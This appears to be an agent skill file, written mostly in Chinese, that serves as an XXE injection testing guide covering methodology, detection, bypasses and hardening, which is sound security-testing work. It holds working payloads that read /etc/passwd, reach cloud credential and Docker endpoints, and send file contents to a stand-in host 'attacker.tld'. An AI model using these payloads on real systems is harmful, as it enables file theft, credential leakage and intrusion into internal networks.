---
name: xxe
description: XXE 测试，用于外部实体注入、文件泄露和通过 XML 解析器的 SSRF
---

# XXE

XML External Entity（XXE）注入是一种解析器级别的缺陷，可实现本地文件读取、对内网控制平面进行 SSRF、通过实体扩展实现拒绝服务攻击，在某些技术栈中还可通过 XInclude/XSLT 或语言特定的包装器实现代码执行。在确认解析器已加固之前，应将所有 XML 输入视为不可信。

## 攻击面

**能力**
- 文件泄露：读取服务器文件和配置
- SSRF：访问元数据服务、内部管理面板、服务端口
- DoS：实体扩展（billion laughs）、外部资源放大

**注入面**
- REST/SOAP/SAML/XML-RPC、文件上传（SVG、Office 文档）
- PDF 生成器、构建/报告流水线、配置导入器

**嵌入（Transclusion）**
- XInclude 和 XSLT `document()` 加载外部资源

## High-Value Targets

**文件上传**
- SVG/MathML、Office（docx/xlsx/ods/odt）、基于 XML 的归档文件
- Android/iOS plist、项目配置导入

**协议**
- SOAP/XML-RPC/WebDAV/SAML（ACS 端点）
- RSS/Atom 订阅源、服务端渲染器和转换器

**隐藏路径**
- 参数："xml"、"upload"、"import"、"transform"、"xslt"、"xsl"、"xinclude"
- 处理指令头（Processing-instruction headers）

## Detection Channels

### 直接回显

- 实体内容内联泄露到 HTTP 响应、转换输出或错误页面中

### Error-Based

- 通过插值消息强制解析器错误，泄露路径片段或文件内容

### OAST

- 通过参数实体和外部 DTD 进行盲 XXE；使用 DNS/HTTP 回调确认
- 将数据编码到请求路径/参数中，以窃取小规模机密（主机名、令牌）

### Timing

- 获取慢速或不可路由的资源，产生可测量的延迟差异（连接超时 vs 读取超时）

## Core Payloads

### 本地文件

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<r>&xxe;</r>
```

### SSRF

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://127.0.0.1:2375/version">]>
<r>&xxe;</r>
```

```xml
<!DOCTYPE x [<!ENTITY xxe SYSTEM "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI">]>
<r>&xxe;</r>
```

### OOB 参数实体

```xml
<!DOCTYPE x [<!ENTITY % dtd SYSTEM "http://attacker.tld/evil.dtd"> %dtd;]>
```

evil.dtd:
```xml
<!ENTITY % f SYSTEM "file:///etc/hostname">
<!ENTITY % e "<!ENTITY &#x25; exfil SYSTEM 'http://%f;.attacker.tld/'>">
%e; %exfil;
```

## Key Vulnerabilities

### 参数实体

- 在 DTD 子集中使用参数实体定义二级实体，用于窃取内容
- 即使通用实体在 XML 树中被清理，此方法仍然有效

### XInclude

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</root>
```

当实体解析被阻止但 XInclude 在流水线中仍然启用时有效。

### XSLT Document

XSLT 处理器可通过 `document()` 获取外部资源：

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/passwd')"/>
  </xsl:template>
</xsl:stylesheet>
```

目标：转换端点、报告引擎（XSLT/Jasper/FOP）、xml-stylesheet PI 消费者。

### 协议包装器

- Java: `jar:`、`netdoc:`
- PHP: `php://filter`、`expect://`（模块启用时）
- Gopher: 当客户端允许非 HTTP 协议时，构造原始请求访问 Redis/FCGI

## Bypass Techniques

**编码变体**
- UTF-16/UTF-7 声明、混合换行符
- CDATA 和注释绕过简单过滤器

**DOCTYPE 变体**
- PUBLIC vs SYSTEM、大小写混用 `<!DoCtYpE>`
- 内部 vs 外部子集、多 DOCTYPE 边界处理

**网络控制**
- 如果网络被阻止但文件系统可读，转向本地文件泄露
- 如果文件被阻止但网络开放，转向 SSRF/OAST

## Special Contexts

### SOAP

```xml
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <!DOCTYPE d [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
    <d>&xxe;</d>
  </soap:Body>
</soap:Envelope>
```

### SAML

- 断言经过 XML 签名，但签名验证之前的上游 XML 解析器仍可能处理实体/XInclude
- 使用最小探针测试 ACS 端点

### SVG 和渲染器

- 内联 SVG 和服务端 SVG→PNG/PDF 渲染器会处理 XML
- 尝试通过实体/XInclude 读取本地文件

### Office 文档

- OOXML（docx/xlsx/pptx）是包含 XML 的 ZIP 包
- 将载荷注入 document.xml、rels 或 drawing XML 并重新打包

## Testing Methodology

1. **盘查消费者** - 端点、上传解析器、后台任务、CLI 工具、转换器、第三方 SDK
2. **能力探测** - 解析器是否接受 DOCTYPE？是否解析外部实体？是否允许网络访问？是否支持 XInclude/XSLT？
3. **建立验证通道** - 错误形态、长度/ETag 差异、OAST 回调
4. **升级利用** - 针对性文件/SSRF 载荷
5. **验证一致性** - 相同的解析器选项在 REST、SOAP、SAML、文件上传和后台任务中必须一致

## Validation

1. 提供证明解析器能力的最小载荷（DOCTYPE/XInclude/XSLT）
2. 用可复现的证据证明可控访问（文件路径或内部 URL）
3. 使用 OAST 确认盲通道，并与触发请求关联
4. 证明跨通道一致性（例如，上传路径和 SOAP 路径表现相同）
5. 界定影响：访问到的确切文件/数据或被证明可达的内部目标

## False Positives

- DOCTYPE 被接受但实体未被解析且无嵌入（transclusion）可用
- 过滤器或沙箱将实体字符串按字面输出（未执行 IO 操作）
- Mock/stub 模拟成功但无网络/文件访问
- XML 仅在客户端处理（无服务器端解析）

## Impact

- 泄露凭据/密钥/配置、代码和环境机密
- 访问云元数据/令牌服务和内部管理面板
- 通过实体扩展或慢速外部资源导致拒绝服务
- 通过 XSLT/expect:// 在不安全的栈中导致代码执行

## Pro Tips

1. 优先使用 OAST；这在生产类路径中是最安静的确认方式
2. 当内容被清理时，使用 error-based 和长度/ETag 差异
3. 探测 XInclude/XSLT；它们通常在实体解析被禁用后仍然启用
4. 将 SSRF 指向内部知名端口（kubelet、Docker、Redis、metadata），优先于公共主机
5. 在上传中，重新打包 OOXML/SVG 而非独立 XML；许多应用会隐式处理这些格式
6. 保持载荷最小化；除非专门测试 DoS，避免 noisy 的 billion-laughs
7. 单独测试后台处理器；它们通常使用不同的解析器设置
8. 在代码/配置中验证解析器选项；不要依赖 WAF 来阻止 DOCTYPE
9. 当 XML 触及下游系统时，结合路径遍历和反序列化
10. 记录每种技术栈的精确解析器行为；防御措施必须匹配实际的库和标志

## Summary

通过加固解析器来消除 XXE：禁止 DOCTYPE、禁用外部实体解析，并对所有代码路径中的 XML 处理器和转换器禁用网络访问。
